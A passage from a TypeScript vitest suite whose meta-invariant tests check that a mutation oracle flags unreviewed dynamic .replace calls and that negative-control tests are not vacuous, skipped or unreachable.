      'const holder = { rawMutation: source[getMethod()] }; const { rawMutation } = holder; rawMutation("old", "new");',
      'const key = "rawMutation"; const holder = { rawMutation: source[getMethod()] }; const { [key]: fn } = holder; fn("old", "new");',
      'let rawMutation; const holder = { rawMutation: source[getMethod()] }; ({ rawMutation } = holder); rawMutation("old", "new");',
      'let rawMutation; const holder = { rawMutation: source[getMethod()] }; ({ rawMutation: rawMutation = () => "safe" } = holder); rawMutation("old", "new");',
      'let rawMutation; ({ rawMutation: rawMutation = source[getMethod()] } = {}); rawMutation("old", "new");',
      'let rawMutation; ({ rawMutation = source[getMethod()] } = {}); rawMutation("old", "new");',
      'const { rawMutation = source[getMethod()] } = {}; rawMutation("old", "new");',
      'const key = "rawMutation"; let fn; const holder = { rawMutation: source[getMethod()] }; ({ [key]: fn } = holder); fn("old", "new");',
      'const invoke = ({ rawMutation }) => rawMutation("old", "new"); const holder = { rawMutation: source[getMethod()] }; invoke(holder);',
      "const rawMutation = source[getMethod()]; rawMutation`old`;",
      "const rawMutation = source[getMethod()]; const bound = rawMutation.bind(source); bound`old`;",
      'function select() { return source[getMethod()]; } select().call(source, "old", "new");',
      'const select = () => source[getMethod()]; const alias = select; alias().call(source, "old", "new");',
      'const select = function named() { return source[getMethod()]; }; const alias = select; alias().call(source, "old", "new");',
      'let holder; const rawMutation = (holder = { rawMutation: source[getMethod()] }).rawMutation; rawMutation("old", "new");',
      'let holder; const rawMutation = (holder ||= { rawMutation: source[getMethod()] }).rawMutation; rawMutation("old", "new");'
    ]) {
      expect(repositoryMutationOracleProblems(mutationInventoryFile, extractedDynamicMethod)).toEqual([
        expect.stringMatching(/invokes a value extracted from an unresolved dynamic computed method/)
      ]);
    }
    const safelyShadowedDynamicMethod = [
      "const rawMutation = source[getMethod()];",
      "{",
      '  const rawMutation = () => "safe";',
      "  rawMutation();",
      "}"
    ].join("\n");
    expect(repositoryMutationOracleProblems(mutationInventoryFile, safelyShadowedDynamicMethod)).toEqual([]);
    expect(
      repositoryMutationOracleProblems(
        mutationInventoryFile,
        'let rawMutation; rawMutation ||= () => "safe"; rawMutation("old", "new");'
      )
    ).toEqual([]);
    expect(
      repositoryMutationOracleProblems(
        mutationInventoryFile,
        'let rawMutation; (rawMutation ||= () => "safe")("old", "new");'
      )
    ).toEqual([]);
    expect(
      repositoryMutationOracleProblems(
        mutationInventoryFile,
        'const rawMutation = (0, () => "safe"); rawMutation("old", "new");'
      )
    ).toEqual([]);
    expect(
      repositoryMutationOracleProblems(
        mutationInventoryFile,
        'let rawMutation; ({ rawMutation: rawMutation = () => "safe" } = {}); rawMutation("old", "new");'
      )
    ).toEqual([]);
    expect(
      repositoryMutationOracleProblems(
        mutationInventoryFile,
        'let rawMutation; ({ rawMutation = () => "safe" } = {}); rawMutation("old", "new");'
      )
    ).toEqual([]);
    expect(
      repositoryMutationOracleProblems(
        mutationInventoryFile,
        'let holder; const rawMutation = (holder ||= { rawMutation: () => "safe" }).rawMutation; rawMutation("old", "new");'
      )
    ).toEqual([]);
    expect(
      repositoryMutationOracleProblems(
        mutationInventoryFile,
        'const invoke = ((fn) => fn.call(source, "old", "new")); invoke(() => "safe");'
      )
    ).toEqual([]);
    expect(
      repositoryMutationOracleProblems(
        mutationInventoryFile,
        'const invoke = (fn) => fn(); let alias = () => "safe"; alias = invoke; alias(() => "also safe");'
      )
    ).toEqual([]);
    expect(
      repositoryMutationOracleProblems(
        mutationInventoryFile,
        'const key = "rawMutation"; ({ rawMutation: () => "safe", [key]: () => "also safe" }).rawMutation("old", "new");'
      )
    ).toEqual([]);
    expect(
      repositoryMutationOracleProblems(
        mutationInventoryFile,
        'const holder = {}; const alias = holder; alias.rawMutation = () => "safe"; holder.rawMutation("old", "new");'
      )
    ).toEqual([]);
    const safelyShadowedDynamicProperty = [
      "const holder = { rawMutation: source[getMethod()] };",
      "{",
      '  const holder = { rawMutation: () => "safe" };',
      '  holder.rawMutation("old", "new");',
      "}"
    ].join("\n");
    expect(repositoryMutationOracleProblems(mutationInventoryFile, safelyShadowedDynamicProperty)).toEqual([]);
    const safelyShadowedShorthandProperty = [
      "const rawMutation = source[getMethod()];",
      "{",
      '  const rawMutation = () => "safe";',
      "  const holder = { rawMutation };",
      '  holder.rawMutation("old", "new");',
      "}"
    ].join("\n");
    expect(repositoryMutationOracleProblems(mutationInventoryFile, safelyShadowedShorthandProperty)).toEqual([]);
    const safelyShadowedDestructuredProperty = [
      "const holder = { rawMutation: source[getMethod()] };",
      "{",
      '  const holder = { rawMutation: () => "safe" };',
      "  const { rawMutation } = holder;",
      '  rawMutation("old", "new");',
      "}"
    ].join("\n");
    expect(repositoryMutationOracleProblems(mutationInventoryFile, safelyShadowedDestructuredProperty)).toEqual([]);
    const safelyShadowedDynamicReturn = [
      "const select = () => source[getMethod()];",
      "{",
      '  const select = () => () => "safe";',
      "  const alias = select;",
      '  alias().call(source, "old", "new");',
      "}"
    ].join("\n");
    expect(repositoryMutationOracleProblems(mutationInventoryFile, safelyShadowedDynamicReturn)).toEqual([]);
    const safelyShadowedDynamicParameter = [
      'const invoke = (fn) => fn.call(source, "old", "new");',
      "{",
      '  const invoke = (value) => "safe";',
      "  const alias = invoke;",
      "  alias(source[getMethod()]);",
      "}"
    ].join("\n");
    expect(repositoryMutationOracleProblems(mutationInventoryFile, safelyShadowedDynamicParameter)).toEqual([]);
    const safelyShadowedDestructuredParameter = [
      'const invoke = ({ rawMutation }) => rawMutation("old", "new");',
      "{",
      "  const invoke = ({ value }) => value;",
      "  invoke({ value: source[getMethod()] });",
      "}"
    ].join("\n");
    expect(repositoryMutationOracleProblems(mutationInventoryFile, safelyShadowedDestructuredParameter)).toEqual([]);

    const unreachableReviewedTransform = [
      "function stripComments(src: string): string {",
      "  if (false) {",
      '    return src.replace(/\\/\\*[\\s\\S]*?\\*\\//g, "");',
      "  }",
      "  return src;",
      "}"
    ].join("\n");
    expect(
      repositoryMutationOracleProblems("entrypoint-guard-invariant.test.ts", unreachableReviewedTransform)
    ).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/unclassified raw \.replace access/),
        "entrypoint-guard-invariant.test.ts expected exactly one entrypoint block-comment stripping, found 0",
        "entrypoint-guard-invariant.test.ts expected exactly one entrypoint line-comment stripping, found 0"
      ])
    );
    const reachableButUnusedReviewedTransforms = [
      "function stripComments(src: string): string {",
      '  src.replace(/\\/\\*[\\s\\S]*?\\*\\//g, "");',
      '  return src.replace(/(^|[^:])\\/\\/[^\\n]*/g, "$1");',
      "}"
    ].join("\n");
    expect(
      repositoryMutationOracleProblems("entrypoint-guard-invariant.test.ts", reachableButUnusedReviewedTransforms)
    ).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/unclassified raw \.replace access/),
        "entrypoint-guard-invariant.test.ts expected exactly one entrypoint block-comment stripping, found 0",
        "entrypoint-guard-invariant.test.ts expected exactly one entrypoint line-comment stripping, found 0"
      ])
    );

    const entrypointSource = await fs.readFile(path.join(repoRoot, "tests/entrypoint-guard-invariant.test.ts"), "utf8");
    expect(repositoryMutationOracleProblems("entrypoint-guard-invariant.test.ts", entrypointSource)).toEqual([]);
    const severedEntrypointConsumer = replaceExactly(
      entrypointSource,
      [
        '      const code = stripComments(await fs.readFile(path.join(scriptsDir, f), "utf8"));',
        "      if (RAW_URL_GUARD.test(code)) offenders.push(f);"
      ].join("\n"),
      [
        '      const code = await fs.readFile(path.join(scriptsDir, f), "utf8");',
        "      if (RAW_URL_GUARD.test(code)) offenders.push(f);"
      ].join("\n")
    );
    expect(repositoryMutationOracleProblems("entrypoint-guard-invariant.test.ts", severedEntrypointConsumer)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/unclassified raw \.replace access/),
        "entrypoint-guard-invariant.test.ts expected exactly one entrypoint block-comment stripping, found 0",
        "entrypoint-guard-invariant.test.ts expected exactly one entrypoint line-comment stripping, found 0"
      ])
    );
    const entrypointHeaderDrift = replaceExactly(
      entrypointSource,
      "// v3.11.6-rc.20 (external audit L-1) + rc.21 (rc.20 re-sweep F2) — script CLI",
      "// v3.11.6-rc.20 (external audit L-1) + rc.21 (rc.20 re-sweep F2) — script CLX"
    );
    expect(repositoryMutationOracleProblems("entrypoint-guard-invariant.test.ts", entrypointHeaderDrift)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/unclassified raw \.replace access/),
        "entrypoint-guard-invariant.test.ts expected exactly one entrypoint block-comment stripping, found 0",
        "entrypoint-guard-invariant.test.ts expected exactly one entrypoint line-comment stripping, found 0"
      ])
    );

    const docsConsistencySource = await fs.readFile(path.join(repoRoot, "tests/docs-consistency.test.ts"), "utf8");
    expect(repositoryMutationOracleProblems("docs-consistency.test.ts", docsConsistencySource)).toEqual([]);
    expect(repositoryMutationOracleProblems("docs-consistency.test.ts", "")).toEqual([
      "docs-consistency.test.ts expected exactly one pdf OCR quote normalization, found 0",
      "docs-consistency.test.ts expected exactly one pdf OCR whitespace normalization, found 0",
      "docs-consistency.test.ts expected exactly one lifecycle whitespace normalization, found 0",
      "docs-consistency.test.ts expected exactly one release gate parenthesis unescape, found 0"
    ]);
    const docsEarlyReturnAfterOcr = replaceExactly(
      docsConsistencySource,
      "  const ocr = normalize(ocrPdf);\n  const problems: string[] = [];",
      "  const ocr = normalize(ocrPdf);\n  return [];\n  const problems: string[] = [];"
    );
    expect(repositoryMutationOracleProblems("docs-consistency.test.ts", docsEarlyReturnAfterOcr)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/unclassified raw \.replace access/),
        "docs-consistency.test.ts expected exactly one pdf OCR quote normalization, found 0",
        "docs-consistency.test.ts expected exactly one pdf OCR whitespace normalization, found 0"
      ])
    );

    for (const mutation of [
      {
        expectedMissing: "pdf OCR quote normalization",
        needle: 'const normalizedQuotes = text.replace(/["\'`]/g, "");',
        replacement: 'const normalizedQuotes = text.replace(/[a-z]/g, "");'
      },
      {
        expectedMissing: "pdf OCR whitespace normalization",
        needle: 'const normalizedWhitespace = normalizedQuotes.replace(/\\s+/g, " ");',
        replacement: 'const normalizedWhitespace = normalizedQuotes.replace(/\\s*/g, " ");'
      },
      {
        expectedMissing: "lifecycle whitespace normalization",
        needle: 'const normalizedLifecycle = lifecycle.replace(/\\s+/g, " ");',
        replacement: 'const normalizedLifecycle = lifecycle.replace(/\\s*/g, " ");'
      },
      {
        expectedMissing: "release gate parenthesis unescape",
        needle: 'const unescapedGate = gate.replace(/\\\\([()])/g, "$1");',
        replacement: 'const unescapedGate = gate.replace(/\\\\([()])/g, "");'
      }
    ]) {
      expect(
        repositoryMutationOracleProblems(
          "docs-consistency.test.ts",
          replaceExactly(docsConsistencySource, mutation.needle, mutation.replacement)
        )
      ).toEqual(
        expect.arrayContaining([
          expect.stringMatching(/unclassified raw \.replace access/),
          `docs-consistency.test.ts expected exactly one ${mutation.expectedMissing}, found 0`
        ])
      );
    }

    const dynamicAliasWithDeadDecoy = replaceExactly(
      docsConsistencySource,
      'const normalizedQuotes = text.replace(/["\'`]/g, "");',
      'const rawReplaceMethod = "replace";\n' +
        '    const normalizedQuotes = text[rawReplaceMethod](/["\'`]/g, "");\n' +
        "    if (false) {\n" +
        '      const normalizedQuotes = text.replace(/["\'`]/g, "");\n' +
        "      void normalizedQuotes;\n" +
        "    }"
    );
    expect(repositoryMutationOracleProblems("docs-consistency.test.ts", dynamicAliasWithDeadDecoy)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/unclassified raw \.replace access/),
        "docs-consistency.test.ts expected exactly one pdf OCR quote normalization, found 0"
      ])
    );

    const relocatedGate = replaceExactly(
      docsConsistencySource,
      'const unescapedGate = gate.replace(/\\\\([()])/g, "$1");',
      'if (false) {\n        const unescapedGate = gate.replace(/\\\\([()])/g, "$1");\n        void unescapedGate;\n      }'
    );
    expect(repositoryMutationOracleProblems("docs-consistency.test.ts", relocatedGate)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/unclassified raw \.replace access/),
        "docs-consistency.test.ts expected exactly one release gate parenthesis unescape, found 0"
      ])
    );

    for (const receiverMutation of [
      '"lint|test \\(22\\)|test \\(24\\)|smoke|audit|coverage|version-consistency|docs|oia|protocol-conformance|package-consumer|mcpb-basic|docker".split("|")',
      "([] as string[])"
    ]) {
      const detachedGateReceiver = replaceExactly(docsConsistencySource, '(m[1] ?? "").split("|")', receiverMutation);
      expect(repositoryMutationOracleProblems("docs-consistency.test.ts", detachedGateReceiver)).toEqual(
        expect.arrayContaining([
          expect.stringMatching(/unclassified raw \.replace access/),
          "docs-consistency.test.ts expected exactly one release gate parenthesis unescape, found 0"
        ])
      );
    }

    const unreachablePdfNormalize = replaceExactly(
      docsConsistencySource,
      "  };\n  const read = normalize(readPdf);",
      "  };\n  return [];\n  const read = normalize(readPdf);"
    );
    expect(repositoryMutationOracleProblems("docs-consistency.test.ts", unreachablePdfNormalize)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/unclassified raw \.replace access/),
        "docs-consistency.test.ts expected exactly one pdf OCR quote normalization, found 0",
        "docs-consistency.test.ts expected exactly one pdf OCR whitespace normalization, found 0"
      ])
    );

    const lifecycleContractLoop = [
      "    for (const contract of [",
      ...REVIEWED_LIFECYCLE_CONTRACTS.map(
        (contract, index) =>
          `      ${JSON.stringify(contract)}${index === REVIEWED_LIFECYCLE_CONTRACTS.length - 1 ? "" : ","}`
      ),
      "    ]) {"
    ].join("\n");
    const lifecycleEmptyIterable = replaceExactly(
      docsConsistencySource,
      lifecycleContractLoop,
      "    for (const contract of []) {"
    );
    expect(repositoryMutationOracleProblems("docs-consistency.test.ts", lifecycleEmptyIterable)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/unclassified raw \.replace access/),
        "docs-consistency.test.ts expected exactly one lifecycle whitespace normalization, found 0"
      ])
    );

    const lifecycleReassignment = replaceExactly(
      replaceExactly(
        docsConsistencySource,
        'const lifecycle = lifecycleMatch?.[1] ?? "";',
        'let lifecycle = lifecycleMatch?.[1] ?? "";'
      ),
      'const normalizedLifecycle = lifecycle.replace(/\\s+/g, " ");',
      `lifecycle = ${JSON.stringify(REVIEWED_LIFECYCLE_CONTRACTS.join(" "))};\n    ` +
        'const normalizedLifecycle = lifecycle.replace(/\\s+/g, " ");'
    );
    expect(repositoryMutationOracleProblems("docs-consistency.test.ts", lifecycleReassignment)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/unclassified raw \.replace access/),
        "docs-consistency.test.ts expected exactly one lifecycle whitespace normalization, found 0"
      ])
    );

    const unreachableReviewedSet =
      "if (false) {\n" +
      '  const normalizedQuotes = text.replace(/["\'`]/g, "");\n' +
      '  const normalizedWhitespace = normalizedQuotes.replace(/\\s+/g, " ");\n' +
      '  const normalizedLifecycle = lifecycle.replace(/\\s+/g, " ");\n' +
      '  const unescapedGate = gate.replace(/\\\\([()])/g, "$1");\n' +
      "}";
    expect(repositoryMutationOracleProblems("docs-consistency.test.ts", unreachableReviewedSet)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/unclassified raw \.replace access/),
        "docs-consistency.test.ts expected exactly one pdf OCR quote normalization, found 0",
        "docs-consistency.test.ts expected exactly one pdf OCR whitespace normalization, found 0",
        "docs-consistency.test.ts expected exactly one lifecycle whitespace normalization, found 0",
        "docs-consistency.test.ts expected exactly one release gate parenthesis unescape, found 0"
      ])
    );

    const files = await collectInvariantTestFiles();
    expect(
      files.length,
      `expected exactly ${EXPECTED_STRUCTURAL_FILE_COUNT} structural-invariant files ` +
        "(*-invariant.test.ts + curated EXTRA_STRUCTURAL_FILES)"
    ).toBe(EXPECTED_STRUCTURAL_FILE_COUNT);
    const sourceOracleFiles = await collectSourceReaderCandidateFiles();
    expect(sourceOracleFiles.map((file) => path.relative(path.join(repoRoot, "tests"), file))).toEqual(
      EXPECTED_SOURCE_READER_CANDIDATE_FILES
    );

    const violations: string[] = [];
    for (const file of files) {
      const rel = path.relative(repoRoot, file);
      const content = await fs.readFile(file, "utf8");
      const err = checkInvariantHasNegativeCoverage(rel, content);
      if (err) violations.push(err);
    }
    expect(violations, violations.join("\n\n")).toEqual([]);

    expect(duplicateStringEntryKeys(EXPECTED_REPOSITORY_MUTATION_HELPER_CALL_ENTRIES)).toEqual([]);
    expect(duplicateStringEntryKeys(EXPECTED_REPOSITORY_MUTATION_HELPER_IMPORT_ENTRIES)).toEqual([]);
    expect(duplicateStringEntryKeys(LOCAL_EXACT_MUTATION_HELPER_AUTHORITY_ENTRIES)).toEqual([]);
    expect(duplicateStringEntryKeys(EXPECTED_REVIEWED_ORDINARY_OWNER_SHA256_ENTRIES)).toEqual([]);
    expect([...EXPECTED_REPOSITORY_MUTATION_HELPER_CALLS.keys()].sort()).toEqual(
      [...EXPECTED_REPOSITORY_MUTATION_HELPER_IMPORTS.keys()].sort()
    );
    const rawMutationInventorySet = new Set<string>(RAW_REPLACE_INVENTORY_FILES);
    expect(EXPECTED_SOURCE_READER_CANDIDATE_FILES.filter((filename) => !rawMutationInventorySet.has(filename))).toEqual(
      []
    );
    expect(entryKeysOutside(EXPECTED_REPOSITORY_MUTATION_HELPER_CALL_ENTRIES, rawMutationInventorySet)).toEqual([]);
    expect([...LOCAL_EXACT_MUTATION_HELPER_AUTHORITIES]).toEqual([
      ["release-integrity.test.ts", ["replaceAllExactly", "replaceExactly"]]
    ]);
    expect(
      [...LOCAL_EXACT_MUTATION_HELPER_AUTHORITIES.keys()].filter((filename) => !rawMutationInventorySet.has(filename))
    ).toEqual([]);
    expect(
      EXPECTED_REPOSITORY_MUTATION_HELPER_IMPORTS.has(EXACT_MUTATION_HELPER_IMPLEMENTATION_FILE) ||
        EXPECTED_REPOSITORY_MUTATION_HELPER_CALLS.has(EXACT_MUTATION_HELPER_IMPLEMENTATION_FILE)
    ).toBe(false);
    expect(
      [...LOCAL_EXACT_MUTATION_HELPER_AUTHORITIES.keys()].filter(
        (filename) =>
          EXPECTED_REPOSITORY_MUTATION_HELPER_IMPORTS.has(filename) ||
          EXPECTED_REPOSITORY_MUTATION_HELPER_CALLS.has(filename)
      )
    ).toEqual([]);
    expect(ownerlessReviewedTransformIds(REVIEWED_ORDINARY_TRANSFORMS)).toEqual([]);
    expect([...EXPECTED_REVIEWED_ORDINARY_OWNER_SHA256.keys()].sort()).toEqual(
      REVIEWED_ORDINARY_TRANSFORMS.map((reviewed) => reviewed.id).sort()
    );
    for (const filename of RAW_REPLACE_INVENTORY_FILES) {
      const source = await fs.readFile(path.join(repoRoot, "tests", filename), "utf8");
      const problems = repositoryMutationOracleProblems(filename, source);
      expect(problems, problems.join("\n")).toEqual([]);
      const expectedHelperCalls = EXPECTED_REPOSITORY_MUTATION_HELPER_CALLS.get(filename);
      const helperSurfaceProblems = repositoryMutationHelperSurfaceProblems(filename, source);
      expect(helperSurfaceProblems, helperSurfaceProblems.join("\n")).toEqual([]);
      if (expectedHelperCalls !== undefined) {
        if (filename === "abs-path-leak-invariant.test.ts") {
          for (const requiredCall of ABS_PATH_SHARED_WRITE_DELEGATE_MUTATIONS) {
            expect(
              exactMutationHelperCallCount(filename, source, requiredCall),
              `${filename} must retain exactly one ${requiredCall.label} exact mutation call`
            ).toBe(1);
          }
        }
        if (filename === "docs-consistency.test.ts") {
          for (const requiredCall of DOCS_CONSISTENCY_CONVERTED_RAW_MUTATIONS) {
            expect(
              exactMutationHelperCallCount(filename, source, requiredCall),
              `${filename} must retain exactly one ${requiredCall.label} exact mutation call`
            ).toBe(1);
          }
        }
      }
    }
  }, 180_000);

  // NEGATIVE control for the META-invariant itself (eats its own dog food).
  // Without these, the check above could trivially pass against a regex bug.

  it("NEGATIVE: checkInvariantHasNegativeCoverage detects file with no coverage", () => {
    const fakeContent = `// just regular code\nimport { describe } from "vitest";\ndescribe("foo", () => {});`;
    const err = checkInvariantHasNegativeCoverage("fake-invariant.test.ts", fakeContent);
    expect(err).toMatch(/no INLINE NEGATIVE control test/);
  });

  it("NEGATIVE: a comment/TODO token with no inline test is REJECTED (rc.23 — closes the audit bypass)", () => {
    // The exact bypass the rc.21 audit reproduced: token only in an aspirational
    // comment, plus a vacuous test. Must NOT satisfy the rule anymore.
    const todoOnly = `// TODO: add a negative-control test later\nit("does a thing", () => { expect(1).toBeGreaterThan(0); });`;
    expect(checkInvariantHasNegativeCoverage("x-invariant.test.ts", todoOnly)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    // And a "covered by sibling" prose comment alone (no inline test, no marker) is also rejected —
    // such files must use the explicit EXEMPT marker (path b), which is unambiguous.
    const proseOnly = `// NEGATIVE control coverage lives in a sibling file\nit("checks", () => { expect(2).toBe(2); });`;
    expect(checkInvariantHasNegativeCoverage("y-invariant.test.ts", proseOnly)).toMatch(/META-INVARIANT-EXEMPT/);
    const deadFunction = `function neverCalled() { it("NEGATIVE: catches drift", () => { expect(run()).toBe(false); }); }`;
    expect(checkInvariantHasNegativeCoverage("dead-function-invariant.test.ts", deadFunction)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const deadBranch = `if (false) { it("NEGATIVE: catches drift", () => { expect(run()).toBe(false); }); }`;
    expect(checkInvariantHasNegativeCoverage("dead-branch-invariant.test.ts", deadBranch)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const deadNestedBranch = `describe("suite", () => { if (false) { it("NEGATIVE: catches drift", () => { expect(run()).toBe(false); }); } });`;
    expect(checkInvariantHasNegativeCoverage("dead-nested-branch-invariant.test.ts", deadNestedBranch)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const registrationAfterReturn = `describe("suite", () => { return; it("NEGATIVE: catches drift", () => { expect(run()).toBe(false); }); });`;
    expect(
      checkInvariantHasNegativeCoverage("after-return-registration-invariant.test.ts", registrationAfterReturn)
    ).toMatch(/no INLINE NEGATIVE control test/);
    const registrationAfterThrow = `describe("suite", () => { throw new Error("stop"); it("NEGATIVE: catches drift", () => { expect(run()).toBe(false); }); });`;
    expect(
      checkInvariantHasNegativeCoverage("after-throw-registration-invariant.test.ts", registrationAfterThrow)
    ).toMatch(/no INLINE NEGATIVE control test/);
    const assertionAfterReturnInNegativeDescribe = `describe("NEGATIVE: claims coverage", () => { return; it("never registered", () => { expect(run()).toBe(false); }); });`;
    expect(
      checkInvariantHasNegativeCoverage(
        "after-return-negative-describe-invariant.test.ts",
        assertionAfterReturnInNegativeDescribe
      )
    ).toMatch(/no INLINE NEGATIVE control test/);
  });

  it("NEGATIVE: checkInvariantHasNegativeCoverage accepts file with NEGATIVE token + asserting body (uppercase)", () => {
    const goodContent = `// has coverage\nit("NEGATIVE: catches drift", () => { expect(check("bad")).toMatch(/x/); });`;
    expect(checkInvariantHasNegativeCoverage("good-invariant.test.ts", goodContent)).toBeNull();
    const explicitFailure = `it("NEGATIVE: catches missed drift", () => { if (!detected()) expect.fail("missed"); });`;
    expect(checkInvariantHasNegativeCoverage("expect-fail-invariant.test.ts", explicitFailure)).toBeNull();
    const positiveAssertionCount = `it("NEGATIVE: requires an assertion", () => { expect.assertions(1); });`;
    expect(checkInvariantHasNegativeCoverage("assertion-count-invariant.test.ts", positiveAssertionCount)).toBeNull();
    const nonSkippedOptions = `it("NEGATIVE: catches drift", { timeout: 1000 }, () => { expect(run()).toBe(false); });`;
    expect(checkInvariantHasNegativeCoverage("options-invariant.test.ts", nonSkippedOptions)).toBeNull();
    const reachableAnd = `it("NEGATIVE: catches drift", () => { true && expect(run()).toBe(false); });`;
    expect(checkInvariantHasNegativeCoverage("reachable-and-invariant.test.ts", reachableAnd)).toBeNull();
    const reachableOr = `it("NEGATIVE: catches drift", () => { false || expect(run()).toBe(false); });`;
    expect(checkInvariantHasNegativeCoverage("reachable-or-invariant.test.ts", reachableOr)).toBeNull();
    const reachableConditional = `it("NEGATIVE: catches drift", () => { true ? expect(run()).toBe(false) : undefined; });`;
    expect(
      checkInvariantHasNegativeCoverage("reachable-conditional-invariant.test.ts", reachableConditional)
    ).toBeNull();
    const conditionalCiSkip = `it("NEGATIVE: catches drift", (ctx) => { if (missingBuild()) return ctx.skip(); expect(run()).toBe(false); });`;
    expect(checkInvariantHasNegativeCoverage("conditional-skip-invariant.test.ts", conditionalCiSkip)).toBeNull();
    const conditionalDestructuredSkip = `it("NEGATIVE: catches drift", ({ skip }) => { if (missingBuild()) return skip(); expect(run()).toBe(false); });`;
    expect(
      checkInvariantHasNegativeCoverage("conditional-destructured-skip-invariant.test.ts", conditionalDestructuredSkip)
    ).toBeNull();
    const skippedSibling = `describe("suite", () => { it.skip("optional", () => {}); it("NEGATIVE: catches drift", () => { expect(run()).toBe(false); }); });`;
    expect(checkInvariantHasNegativeCoverage("skipped-sibling-invariant.test.ts", skippedSibling)).toBeNull();
  });

  it("NEGATIVE: checkInvariantHasNegativeCoverage accepts negative-control describe with asserting nested test (hyphenated)", () => {
    const goodContent = `// has coverage\ndescribe("foo — negative-control via fixtures", () => { it("flags drift", () => { expect(run()).toBe(false); }); });`;
    expect(checkInvariantHasNegativeCoverage("good-invariant.test.ts", goodContent)).toBeNull();
  });

  it("NEGATIVE: an EMPTY-body negative control is REJECTED (rc.26 — closes the vacuity bypass)", () => {
    // The HIGH-1 gap the rc.25 audit found: a title with the token but a body
    // that asserts NOTHING is vacuous — the exact thing this META-invariant forbids.
    const emptyBody = `// header\nit("NEGATIVE: catches drift", () => {});`;
    expect(checkInvariantHasNegativeCoverage("empty-invariant.test.ts", emptyBody)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const vacuousExpression = `it("NEGATIVE: claims coverage", () => true);`;
    expect(checkInvariantHasNegativeCoverage("vacuous-expression.test.ts", vacuousExpression)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const borrowedAssertion =
      `it("NEGATIVE: claims coverage", () => true);\n` +
      `it("ordinary positive", () => { expect(run()).toBe(true); });`;
    expect(checkInvariantHasNegativeCoverage("borrowed-assertion.test.ts", borrowedAssertion)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const assertionString = `it("NEGATIVE: claims coverage", () => "expect(run()).toBe(false)");`;
    expect(checkInvariantHasNegativeCoverage("assertion-string.test.ts", assertionString)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const assertionRegex = String.raw`it("NEGATIVE: claims coverage", () => /expect\(run\(\)\)\.toBe\(false\)/);`;
    expect(checkInvariantHasNegativeCoverage("assertion-regex.test.ts", assertionRegex)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const assertionComment =
      `it("NEGATIVE: claims coverage", () => {\n` + `  return true; // expect(run()).toBe(false)\n` + `});`;
    expect(checkInvariantHasNegativeCoverage("assertion-comment.test.ts", assertionComment)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const deadNestedAssertion =
      `it("NEGATIVE: claims coverage", () => {\n` +
      `  const neverCalled = () => expect(run()).toBe(false);\n` +
      `  return true;\n` +
      `});`;
    expect(checkInvariantHasNegativeCoverage("dead-nested-assertion.test.ts", deadNestedAssertion)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const bareExpect = `it("NEGATIVE: claims coverage", () => { expect(value); });`;
    expect(checkInvariantHasNegativeCoverage("bare-expect.test.ts", bareExpect)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const zeroAssertions = `it("NEGATIVE: claims coverage", () => { expect.assertions(0); });`;
    expect(checkInvariantHasNegativeCoverage("zero-assertions.test.ts", zeroAssertions)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const dynamicAssertions = `it("NEGATIVE: claims coverage", () => { expect.assertions(count); });`;
    expect(checkInvariantHasNegativeCoverage("dynamic-assertions.test.ts", dynamicAssertions)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const afterReturn = `it("NEGATIVE: claims coverage", () => { return; expect(run()).toBe(false); });`;
    expect(checkInvariantHasNegativeCoverage("after-return.test.ts", afterReturn)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const literalFalse = `it("NEGATIVE: claims coverage", () => { if (false) expect(run()).toBe(false); });`;
    expect(checkInvariantHasNegativeCoverage("literal-false.test.ts", literalFalse)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const falseAndAssertion = `it("NEGATIVE: claims coverage", () => { false && expect(run()).toBe(false); });`;
    expect(checkInvariantHasNegativeCoverage("false-and.test.ts", falseAndAssertion)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const trueOrAssertion = `it("NEGATIVE: claims coverage", () => { true || expect(run()).toBe(false); });`;
    expect(checkInvariantHasNegativeCoverage("true-or.test.ts", trueOrAssertion)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const falseLoopAssertion = `it("NEGATIVE: claims coverage", () => { while (false) expect(run()).toBe(false); });`;
    expect(checkInvariantHasNegativeCoverage("false-loop.test.ts", falseLoopAssertion)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const falseForAssertion = `it("NEGATIVE: claims coverage", () => { for (; false; ) expect(run()).toBe(false); });`;
    expect(checkInvariantHasNegativeCoverage("false-for.test.ts", falseForAssertion)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const falseConditionalAssertion = `it("NEGATIVE: claims coverage", () => { false ? expect(run()).toBe(false) : true; });`;
    expect(checkInvariantHasNegativeCoverage("false-conditional.test.ts", falseConditionalAssertion)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const skippedBeforeAssertion = `it("NEGATIVE: claims coverage", (ctx) => { ctx.skip(); expect(run()).toBe(false); });`;
    expect(checkInvariantHasNegativeCoverage("runtime-skipped.test.ts", skippedBeforeAssertion)).toMatch(
      /no INLINE NEGATIVE control test/
    );
    const awaitedSkipBeforeAssertion = `it("NEGATIVE: claims coverage", async (ctx) => { await ctx.skip(); expect(run()).toBe(false); });`;
